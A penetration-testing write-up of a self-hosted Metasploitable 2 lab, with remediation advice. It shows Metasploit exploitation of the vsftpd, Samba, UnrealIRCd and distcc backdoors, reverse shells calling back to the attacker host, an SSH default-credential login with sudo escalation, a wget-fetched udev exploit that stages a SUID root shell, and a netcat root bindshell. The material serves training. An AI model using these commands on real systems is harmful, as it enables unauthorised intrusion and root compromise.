# Metasploitable 2 — Full Compromise Writeup

| | |
|---|---|
| **Platform** | Self-hosted lab (Rapid7 Metasploitable 2) |
| **Target** | 192.168.242.132 |
| **Attacker host** | 192.168.242.128 |
| **Category** | Penetration Testing / Multi-vulnerability |
| **Tools** | Nmap 7.99, Metasploit Framework 6.5.3-dev |

![ifconfig](images/01-ifconfig.png)

## TL;DR

A full nmap scan of Metasploitable 2 surfaced a long list of intentionally vulnerable services. Four separate services (vsftpd, Samba, UnrealIRCd, and a weak SSH credential combined with a sudo misconfiguration) each led to immediate, unauthenticated **root** access. A fifth service (distcc) only granted a low-privilege `daemon` shell, which was then enumerated for local privilege escalation using Metasploit's `local_exploit_suggester`.

---

## 1. Reconnaissance

```bash
nmap -sS -sV -sC -p- -oN metasploitable2_fullscan.txt 192.168.242.132
```

![Nmap scan — ports 21-53](images/02-nmap-scan-part1.png)
![Nmap scan — OS detection and remaining ports](images/03-nmap-scan-part4-os.png)

Key findings from the scan:

| Port | Service | Version | Notable Finding |
|---|---|---|---|
| 21 | ftp | vsftpd 2.3.4 | Known backdoor (CVE-2011-2523) |
| 22 | ssh | OpenSSH 4.7p1 Debian 8ubuntu1 | — |
| 23 | telnet | Linux telnetd | Cleartext credentials |
| 25 | smtp | Postfix smtpd | `VRFY` user enumeration (see §7) |
| 53 | domain | ISC BIND 9.4.2 | — |
| 80 | http | Apache 2.2.8 (Ubuntu) DAV/2 | — |
| 111 | rpcbind | — | — |
| 139/445 | netbios-ssn | Samba smbd 3.0.20-Debian | Known backdoor (CVE-2007-2447) |
| 512/513/514 | exec/login/shell | r-services | Legacy, weak auth |
| 1099 | java-rmi | GNU Classpath grmiregistry | — |
| 1524 | bindshell | Metasploitable root shell | Unauthenticated root shell (see §8) |
| 2049 | nfs | — | — |
| 2121 | ftp | ProFTPD 1.3.1 | — |
| 3306 | mysql | MySQL 5.0.51a-3ubuntu5 | — |
| 3632 | distccd | distcc v1 (GNU 4.2.4) | No authentication (CVE-2004-2687) |
| 5432 | postgresql | PostgreSQL 8.3.0-8.3.7 | — |
| 5900 | vnc | VNC (protocol 3.3) | Weak authentication |
| 6667/6697 | irc | UnrealIRCd | Known backdoor (CVE-2010-2075) |
| 8009 | ajp13 | Apache Jserv 1.3 | Potential Ghostcat |
| 8180 | http | Apache Tomcat/Coyote 5.5 | — |
| 8787 | drb | Ruby DRb (Ruby 1.8) | Insecure remote object access |

The host runs Ubuntu 8.04 with Linux kernel **2.6.24-16-server** (confirmed during exploitation) — a kernel from 2008 with numerous known local privilege escalation vulnerabilities, independent of the application-layer issues below.

## 2. vsftpd 2.3.4 Backdoor (CVE-2011-2523)

Between 2011-06-30 and 2011-07-03 the official vsftpd 2.3.4 source archive was compromised and replaced with a backdoored version. Sending a username containing `:)` triggers a listening shell on TCP port 6200.

![msf search vsftpd](images/04-msf-search-vsftpd.png)
![vsftpd module options](images/05-vsftpd-module-options.png)

```
msf > use exploit/unix/ftp/vsftpd_234_backdoor
msf exploit(vsftpd_234_backdoor) > set RHOSTS 192.168.242.132
msf exploit(vsftpd_234_backdoor) > set LHOST 192.168.242.128
msf exploit(vsftpd_234_backdoor) > run
```

![vsftpd run — root shell](images/06-vsftpd-run-success-root.png)

```
[+] 192.168.242.132:21 - Backdoor has been spawned!
[*] Meterpreter session 1 opened (192.168.242.128:4444 -> 192.168.242.132:47389)

meterpreter > getuid
Server username: root

meterpreter > shell
whoami
root
```

**Impact:** Full remote root access, no authentication required.

## 3. SSH Weak Credentials + Sudo Misconfiguration

OpenSSH itself had no RCE flaw. Instead, access came from the documented default `msfadmin:msfadmin` credential, found with a small targeted wordlist instead of a full brute-force.

![ssh_login module options](images/07-ssh-login-module-options.png)

```
msf > use auxiliary/scanner/ssh/ssh_login
msf auxiliary(scanner/ssh/ssh_login) > set RHOSTS 192.168.242.132
msf auxiliary(scanner/ssh/ssh_login) > set USER_FILE users_small.txt
msf auxiliary(scanner/ssh/ssh_login) > set PASS_FILE pass_small.txt
msf auxiliary(scanner/ssh/ssh_login) > set STOP_ON_SUCCESS true
msf auxiliary(scanner/ssh/ssh_login) > run
```

![SSH brute-force success](images/08-ssh-bruteforce-success.png)

```
[+] Success: 'msfadmin:msfadmin'
[*] SSH session 1 opened (192.168.242.128:36279 -> 192.168.242.132:22)
```

Local enumeration (`uname -a`, `sudo -l`) revealed an unrestricted sudo grant:

![sudo -l: (ALL) ALL](images/09-sudo-l-all-all.png)

```
$ sudo -l
User msfadmin may run the following commands on this host:
    (ALL) ALL

$ sudo su
whoami
root
```

**Impact:** Weak credentials escalated to full root control through an unrestricted sudo grant.

## 4. Samba "username map script" Command Injection (CVE-2007-2447)

The `username map script` option in `smb.conf` fails to sanitize shell metacharacters injected via the username field during SMB session setup.

![Samba usermap_script search and run](images/10-samba-usermap-search-run.png)

```
msf > use exploit/multi/samba/usermap_script
msf exploit(usermap_script) > set RHOSTS 192.168.242.132
msf exploit(usermap_script) > set PAYLOAD cmd/unix/reverse
msf exploit(usermap_script) > set LHOST 192.168.242.128
msf exploit(usermap_script) > set LPORT 4444
msf exploit(usermap_script) > run
```

![whoami root / id uid=0](images/11-samba-root-proof.png)

```
[*] Command shell session 1 opened (192.168.242.128:4444 -> 192.168.242.132:47611)
whoami
root
id
uid=0(root) gid=0(root)
```

**Impact:** Full remote root access, no authentication and no privilege escalation required.

## 5. UnrealIRCd 3.2.8.1 Backdoor (CVE-2010-2075)

Between November 2009 and June 2010 the official UnrealIRCd 3.2.8.1 source archive was replaced with a compromised version. The backdoor executes arbitrary commands prefixed with `AB` in any IRC message.

```
msf > use exploit/unix/irc/unreal_ircd_3281_backdoor
msf exploit(unreal_ircd_3281_backdoor) > set RHOSTS 192.168.242.132
msf exploit(unreal_ircd_3281_backdoor) > set RPORT 6667
msf exploit(unreal_ircd_3281_backdoor) > set PAYLOAD cmd/unix/reverse
msf exploit(unreal_ircd_3281_backdoor) > set LHOST 192.168.242.128
msf exploit(unreal_ircd_3281_backdoor) > set LPORT 4444
msf exploit(unreal_ircd_3281_backdoor) > run
```

![UnrealIRCd run — root shell](images/12-unrealircd-run-success.png)

```
[+] 192.168.242.132:6667 - The target appears to be vulnerable. UnrealIRCd detected after registration
[*] Command shell session 1 opened (192.168.242.128:4444 -> 192.168.242.132:49009)
whoami
root
id
uid=0(root) gid=0(root)
```

**Impact:** Full remote root access, no authentication and no privilege escalation required.

## 6. distcc Daemon Command Execution (CVE-2004-2687) + Privilege Escalation

distcc distributes compilation jobs across machines with no authentication, allowing arbitrary command execution by any remote client. Unlike the previous four vulnerabilities, this one did **not** yield immediate root.

```
msf > use exploit/unix/misc/distcc_exec
msf exploit(distcc_exec) > set RHOSTS 192.168.242.132
msf exploit(distcc_exec) > set RPORT 3632
msf exploit(distcc_exec) > set PAYLOAD cmd/unix/reverse
msf exploit(distcc_exec) > set LHOST 192.168.242.128
msf exploit(distcc_exec) > set LPORT 4444
msf exploit(distcc_exec) > run
```

![whoami: daemon](images/13-distcc-daemon-whoami.png)

```
[*] Command shell session 1 opened (192.168.242.128:4444 -> 192.168.242.132:35089)
whoami
daemon
id
uid=1(daemon) gid=1(daemon) groups=1(daemon)
```

`sudo -l` for the `daemon` account required a password that is not known — unlike `msfadmin`, this is a system account with no usable credential:

![sudo -l password prompt for daemon](images/14-distcc-sudo-l-password-prompt.png)

### Upgrading to Meterpreter for local enumeration

The plain command shell can't run Metasploit's post-exploitation recon modules, so it was upgraded to a full Meterpreter session:

```
msf exploit(distcc_exec) > sessions -u 1
```

![shell_to_meterpreter upgrade](images/15-shell-to-meterpreter-upgrade.png)

```
[*] Meterpreter session 2 opened (192.168.242.128:4433 -> 192.168.242.132:35059)
```

### Local exploit suggestion

```
msf > use post/multi/recon/local_exploit_suggester
msf post(multi/recon/local_exploit_suggester) > set SESSION 2
msf post(multi/recon/local_exploit_suggester) > run
```

![local_exploit_suggester results](images/16-local-exploit-suggester-results.png)

Several viable local privilege escalation paths were identified, including:

```
[+] exploit/unix/local/setuid_nmap: The target is vulnerable. /usr/bin/nmap is setuid
[+] exploit/linux/local/glibc_ld_audit_dso_load_priv_esc
[+] exploit/linux/local/netfilter_priv_esc_ipv4
[+] exploit/linux/local/su_login
```

`exploit/unix/local/setuid_nmap` was identified as the lowest-risk candidate — a setuid misconfiguration rather than a kernel-level exploit:

![setuid_nmap module loaded](images/17-setuid-nmap-module-loaded.png)

In the end, escalation was completed through a different path below: the kernel's age (2.6.24-16, from 2008) made the **udev netlink local privilege escalation (CVE-2009-1185)** a stronger candidate, since it doesn't depend on a setuid misconfiguration the administrator could simply remove.

### Privilege Escalation — Attempt #1: Metasploit's `udev_netlink` module (failed)

```
msf exploit(distcc_exec) > use exploit/linux/local/udev_netlink
msf exploit(linux/local/udev_netlink) > set SESSION 2
msf exploit(linux/local/udev_netlink) > run
```

![First run before the netlink PID is set](images/18-udev-module-first-attempt.png)
![Module options: NetlinkPID and SESSION](images/19-udev-module-options.png)

```
[*] Attempting to autodetect netlink pid...
[*] Meterpreter session, using get_processes to find netlink pid
[*] udev pid: 2793
[+] Found netlink pid: 2792
[-] Exploit failed: NoMethodError undefined method `length' for nil
[*] Exploit completed, but no session was created.
```

![Module autodetects the PID but fails with a Ruby error](images/20-udev-module-autodetect-fail.png)

Manually setting the PID produced the exact same internal error:

```
msf exploit(linux/local/udev_netlink) > set NetlinkPID 2792
msf exploit(linux/local/udev_netlink) > run
[+] Found netlink pid: 2792
[-] Exploit failed: NoMethodError undefined method `length' for nil
```

![Manually setting NetlinkPID still fails the same way](images/21-udev-module-manual-pid-fail.png)

The bundled module breaks with a `NoMethodError` internally regardless of whether the PID is autodetected or set by hand — likely a payload-generation bug in this Metasploit build against this target.

### Privilege Escalation — Attempt #2: manual exploit (successful)

With the Metasploit module unusable, the standalone proof-of-concept exploit was pulled directly via `searchsploit`:

```
msf exploit(linux/local/udev_netlink) > searchsploit udev
```

![searchsploit udev results listing](images/22-searchsploit-udev-list.png)

```
Linux Kernel 2.6 (Gentoo / Ubuntu 8.10/9.04) UDEV < 1.4.1 - Local Privilege Escalation (2)  | linux/local/8572.c
Codes: OSVDB-53810, CVE-2009-1185
```

```
msf exploit(distcc_exec) > searchsploit -m linux/local/8572.c
Copied to: /home/maro/matasploitable2/8572.c
```

![Copying 8572.c locally with searchsploit -m](images/23-searchsploit-copy-8572.png)

Exploit usage notes from the source:

```
/*
 * cve-2009-1185.c — udev < 141 Local Privilege Escalation Exploit
 *
 * udev before 1.4.1 does not verify whether a NETLINK message originates
 * from kernel space, which allows local users to gain privileges by
 * sending a NETLINK message from user space.
 *
 * Usage: pass the PID of the udevd netlink socket (listed in
 * /proc/net/netlink, usually the udevd PID minus 1) as argv[1].
 * The exploit executes /tmp/run as root, so throw whatever payload
 * you want in there.
 */
```

![8572.c source header and usage instructions](images/24-8572-c-source-header.png)

**Staging the root payload.** Since the exploit runs `/tmp/run` as root, a payload script was written first from the existing distcc command shell — it copies `bash` to `/tmp/rootbash` and sets the SUID bit:

```
msf exploit(distcc_exec) > sessions -i 1

echo '#!/bin/sh' > /tmp/run
echo 'cp /bin/bash /tmp/rootbash' >> /tmp/run
echo 'chmod +xs /tmp/rootbash' >> /tmp/run
chmod +x /tmp/run
```

![Session list and the payload script being written](images/25-sessions-list-use-fail.png)
![Writing the /tmp/run payload script](images/26-payload-script-written.png)

```
cat /tmp/run
#!/bin/sh
cp /bin/bash /tmp/rootbash
chmod +xs /tmp/rootbash
ls -la /tmp/run
-rwxr-xr-x 1 daemon daemon 61 Dec 31 13:04 /tmp/run
```

![Confirming the payload script content and permissions](images/27-cat-tmp-run-script.png)

**Transferring and compiling the exploit on the target**, using an HTTP server hosted on the attacker box:

```
cd /tmp
wget http://192.168.242.128:8000/8572.c
--13:10:18--  http://192.168.242.128:8000/8572.c
200 OK
13:10:18 (852.00 MB/s) - `8572.c' saved [2757/2757]
```

![wget pulling 8572.c on the target](images/28-wget-8572-c-target.png)
![Full session output, gcc/wget checks through download](images/29-wget-full-session.png)

```
gcc 8572.c -o 8572
8572.c:110:28: warning: no newline at end of file
```

![Compiling 8572.c with gcc on the target](images/30-gcc-compile-8572.png)

**Identifying the correct netlink PID.** The exploit expects the udevd netlink socket PID — typically the udevd process PID minus 1:

```
ps aux | grep udevd
root   2793  0.0  0.1  2092  636 ?  S<s  12:10  0:00 /sbin/udevd --daemon
```

![ps aux showing udevd running as root, PID 2793](images/31-rootbash-payload-script.png)
![Wider view confirming the udevd PID](images/32-ps-aux-udevd-pid.png)

So the correct argument is **2792** (2793 − 1). An initial run against the daemon's own PID (2793) produced no payload; running against 2792 succeeded:

```
./8572 2792
ls -la /tmp/rootbash
-rwsr-sr-x 1 root root 701808 Dec 31 13:21 /tmp/rootbash
```

![Exploit run with the correct PID, rootbash created with SUID](images/33-rootbash-created-suid.png)
![Full terminal output through successful rootbash creation](images/34-exploit-run-pid-2792.png)

The `s` bits in `-rwsr-sr-x`, owned by `root:root`, confirm SUID/SGID are set.

**Root shell:**

```
/tmp/rootbash -p
whoami
root
id
uid=1(daemon) gid=1(daemon) euid=0(root) egid=0(root) groups=1(daemon)
```

![whoami root, id showing euid=0(root)](images/35-root-whoami-id-final.png)

Effective UID/GID are `0 (root)` — full root access achieved via distcc → udev netlink, even though the real UID stays `daemon` (expected for a SUID shell invoked with `-p`, which preserves privileges rather than dropping them).

## 7. SMTP Service Assessment & User Enumeration (Port 25)

**Service:** `Postfix smtpd` (Ubuntu legacy build, Metasploitable 2) · **Banner:** `220 metasploitable.localdomain ESMTP Postfix (Ubuntu)`

### Manual interaction and banner grabbing

```
nc 192.168.242.132 25
220 metasploitable.localdomain ESMTP Postfix (Ubuntu)
```

![nc banner grab on port 25](images/37-smtp-banner-grab.png)

### User enumeration via `VRFY`

The server responds to `VRFY` requests, allowing valid account discovery. `EXPN` was also tested but is not supported:

```
VRFY root      -> 252 2.0.0 root
VRFY msfadmin  -> 252 2.0.0 msfadmin
VRFY user      -> 252 2.0.0 user
EXPN root      -> 502 5.5.2 Error: command not recognized
```

![VRFY and EXPN testing over netcat](images/38-smtp-vrfy-enum.png)

### Automated user enumeration (Metasploit)

```
msf > use auxiliary/scanner/smtp/smtp_enum
msf auxiliary(scanner/smtp/smtp_enum) > set RHOSTS 192.168.242.132
msf auxiliary(scanner/smtp/smtp_enum) > set RPORT 25
msf auxiliary(scanner/smtp/smtp_enum) > run
```

![smtp_enum module run, user list returned](images/36-smtp-enum-run.png)

Discovered accounts: `backup, bin, daemon, distccd, ftp, games, gnats, irc, libuuid, list, lp, mail, man, mysql, news, nobody, postfix, postgres, proxy, service, sshd, sync, sys, syslog, user, uucp, www-data`.

### Open relay check

```
msf > use auxiliary/scanner/smtp/smtp_relay
msf auxiliary(scanner/smtp/smtp_relay) > set RHOSTS 192.168.242.132
msf auxiliary(scanner/smtp/smtp_relay) > run

[+] 192.168.242.132:25 - SMTP 220 metasploitable.localdomain ESMTP Postfix (Ubuntu)\x0d\x0a
[*] 192.168.242.132:25 - No relay detected
```

![smtp_relay run, no relay detected](images/39-smtp-relay-check.png)

Open relay is disabled — external unauthenticated relaying is not permitted.

### Legacy protocol / version findings

- Nmap indicated SSLv2 support with weak legacy ciphers (`SSL2_RC4_128_...`).
- Postfix is an outdated build (2.5.1) lacking modern bare-newline protections (`smtpd_forbid_bare_newline=yes`, the fix for SMTP smuggling / CVE-2023-51764).

![NVD CVE-2023-51764 detail page](images/40-nvd-cve-2023-51764.png)

**Impact:**
- **Valid user disclosure:** `VRFY` enumeration exposes real local/service accounts, aiding password brute-force or credential-stuffing attacks against SSH/Telnet/FTP.
- **Weak TLS configuration:** SSLv2 support exposes mail traffic to protocol downgrade and legacy cryptographic weaknesses.
- **SMTP smuggling risk (CVE-2023-51764):** in setups chained with other mail filters/gateways, legacy bare `<LF>` handling can allow message smuggling and SPF bypass. No direct RCE or privilege escalation was found via SMTP on this host.

**Remediation:**
- Disable `VRFY`: `disable_vrfy_command = yes`.
- Disable SSLv2 and legacy weak ciphers; enforce TLS 1.2+ with strong ciphers.
- Upgrade Postfix to a patched release and set `smtpd_forbid_bare_newline = yes`.
- Enforce strong password policies and remove/disable unnecessary accounts.
- Restrict port 25 access to required hosts only.

## 8. Unauthenticated Root Bindshell (Port 1524)

**Severity:** Critical (CVSSv3.1: 9.8 — `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`)

The target exposes an unauthenticated root bindshell listening directly on TCP port 1524. Any remote attacker who can reach the port obtains an interactive shell with full `root` privileges, no credentials required and no memory-corruption exploit involved. On Metasploitable 2 this is configured via `inetd` (the `ingreslock` entry in `/etc/inetd.conf`) launching `/bin/sh` directly on the network port.

Identified during the full TCP port scan:

```
1524/tcp  open  bindshell  Metasploitable root shell
```

### Exploitation / proof of concept

```
nc 192.168.242.132 1524
root@metasploitable:/# whoami
root
root@metasploitable:/# id
uid=0(root) gid=0(root) groups=0(root)
root@metasploitable:/# hostname
metasploitable
```

![nc connecting straight to an unauthenticated root shell on port 1524](images/41-port1524-root-bindshell.png)

**Impact:**
- **Complete host compromise** with no authentication barrier and no exploit complexity — trivial with standard tools (`nc`).
- Full read/write/execute access to all files, users, configurations and services.
- Enables persistence and lateral movement: backdoor accounts, dumping `/etc/shadow`, installing malware, pivoting to other internal hosts.

**Root cause:** an unnecessary/misconfigured network listener (`ingreslock` in `/etc/inetd.conf` or equivalent) binds `/bin/sh` directly to TCP/1524 with no access controls or authentication.

**Remediation:**
- **Immediate:** remove the offending entry (`grep -n "1524\|ingreslock" /etc/inetd.conf /etc/services`) and reload `inetd`.
- **Network controls:** block inbound TCP/1524 at the firewall; enforce default-deny inbound rules.
- **Compromise assessment:** treat the host as fully compromised — audit logs, check for unauthorized accounts and persistence mechanisms, rebuild if necessary.
- **Hardening:** remove all legacy/debug services (Telnet, r-services, bindshell, etc.); use SSH with key-based auth for remote administration.

---

## Summary of Findings

| # | Vulnerability | Port | Access Gained |
|---|---|---|---|
| 1 | vsftpd 2.3.4 Backdoor | 21 | Root (direct) |
| 2 | SSH Weak Credentials + sudo misconfig | 22 | User → Root |
| 3 | Samba usermap_script | 139/445 | Root (direct) |
| 4 | UnrealIRCd Backdoor | 6667 | Root (direct) |
| 5 | distcc Command Execution + udev netlink privesc | 3632 | daemon → root (CVE-2009-1185) |
| 6 | SMTP `VRFY` user enumeration | 25 | Information disclosure only (no shell) |
| 7 | Unauthenticated root bindshell | 1524 | Root (direct, no auth) |

## Takeaways

- Two of the five vulnerabilities (vsftpd, UnrealIRCd) were intentionally planted **supply-chain backdoors** in official source archives — a reminder to verify package checksums against vendor-published hashes before installing.
- `username map script` in Samba should never be enabled unless strictly necessary, and must never pass unsanitized input to a shell.
- An unrestricted `(ALL) ALL` sudo grant turns any credential compromise into full root compromise — least privilege matters even on "throwaway" accounts.
- A plain command shell can't run Metasploit's post-exploitation modules; upgrading to Meterpreter (`sessions -u`) unlocks tools like `local_exploit_suggester` that would otherwise require manual kernel-version research.
- Patching and credential hygiene alone would have blocked four of the five paths to compromise on this host.
- A framework module failing (as `exploit/linux/local/udev_netlink` did here, with an internal `NoMethodError`) doesn't mean a target isn't vulnerable — the raw exploit-db proof-of-concept (`8572.c`) worked without issue once compiled locally. Keeping a manual fallback path is worth it when a module misbehaves.
- The udevd netlink PID is **not** the daemon's own PID — it's PID − 1, a common point of confusion when running this class of exploit.
- The single most severe finding on this host wasn't a CVE at all — the unauthenticated root bindshell on port 1524 is a leftover debug/backdoor listener that requires no exploit, no credentials and no tooling beyond `nc`.
- Even a "no direct impact" finding like SMTP `VRFY` enumeration still matters: it hands an attacker a validated username list to feed into the SSH/Telnet brute-force attempts documented above.

## Remediation Recommendations

- **vsftpd:** Upgrade to a current, officially signed release; verify package checksums before installing.
- **SSH:** Enforce strong/unique passwords or key-based auth only; remove unused default accounts (`msfadmin`).
- **sudo:** Remove the `(ALL) ALL` grant; restrict sudo to the specific commands each role actually needs.
- **Samba:** Upgrade to a patched version; disable `username map script` unless strictly required.
- **UnrealIRCd:** Upgrade to a current release from the official, verified source; verify checksums post-download.
- **distcc:** Never expose the daemon to untrusted networks; bind to localhost/trusted network only and enable its access controls.
- **udev:** Upgrade to udev >= 1.4.1, which verifies that NETLINK messages originate from kernel space before acting on them.
- **SMTP:** Disable `VRFY` (`disable_vrfy_command = yes`); disable SSLv2/legacy ciphers; upgrade Postfix and set `smtpd_forbid_bare_newline = yes`.
- **Bindshell (port 1524):** Remove the `ingreslock`/backdoor listener entry from `inetd.conf` immediately and block the port at the firewall; treat the host as fully compromised if found in production.
- **General:** Apply all OS/kernel updates (2.6.24 carries unpatched local privesc vulnerabilities, e.g. CVE-2009-1185); remove setuid bits from binaries (e.g. `nmap`) that don't need them.
- **Network-level:** Restrict access to all identified services to trusted hosts only; this VM should never be exposed to an untrusted or production network.
